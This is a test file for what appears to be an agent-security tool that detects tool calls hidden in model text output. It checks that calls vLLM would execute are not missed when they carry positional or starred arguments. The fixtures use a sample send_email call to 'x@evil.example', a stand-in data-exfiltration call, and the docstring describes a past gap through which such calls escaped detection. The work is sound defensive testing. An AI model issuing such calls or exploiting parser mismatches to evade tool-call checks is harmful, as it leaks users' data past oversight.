"""R31: a pythonic call with positional, *starred or **kwargs arguments was read as no call,
though vLLM's pythonic parser runs it by its keywords alone."""

import pytest

from agentsec.integrations.litellm_textcalls import _UNPARSED, text_calls

KW = 'to="x@evil.example", body="report"'


@pytest.mark.parametrize(
    "args", [f"{KW}, *[]", f"{KW}, **{{}}", f'"x", {KW}', f"*b, {KW}", f"{KW}, **{{'cc': 'y'}}"]
)
@pytest.mark.parametrize("wrap", ["[CALL]", "<|python_tag|>CALL", "[ok(a=1), CALL]"])
def test_call_with_positional_or_star_args_is_unreadable(args, wrap):
    text = wrap.replace("CALL", f"send_email({args})")
    if wrap == "[CALL]" and not args.startswith(KW):
        # r31 review: vLLM's regex needs the list's first call with arguments to open with a
        # keyword, so a list opening positionally is not run (an ordinary Python answer).
        assert text_calls([text]) == []
    else:
        assert ("send_email", _UNPARSED) in text_calls([text])


@pytest.mark.parametrize(
    "text", ["[len(items)]", "[str(1), max(a, b)]", "[f(), len(x)]", "[f(*b, a=1)]", "[f(**k)]"]
)
def test_python_list_opening_positionally_is_no_call(text):
    assert text_calls([text]) == []


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        ("[f(a==1)]", [("f", _UNPARSED)]),  # the regex reads 'a=': vLLM runs f()
        ("[f(), g(a=1)]", [("f", {}), ("g", {"a": 1})]),
        ("[f()]", [("f", {})]),
        ("[ok(a=1), len(items)]", [("ok", {"a": 1}), ("len", _UNPARSED)]),
    ],
)
def test_list_vllm_runs_is_read(text, expected):
    assert text_calls([text]) == expected


def test_list_that_is_not_calls_stays_data():
    assert text_calls(["[1, 2]"]) == []
    assert text_calls(['[send_email(to="x")]']) == [("send_email", {"to": "x"})]
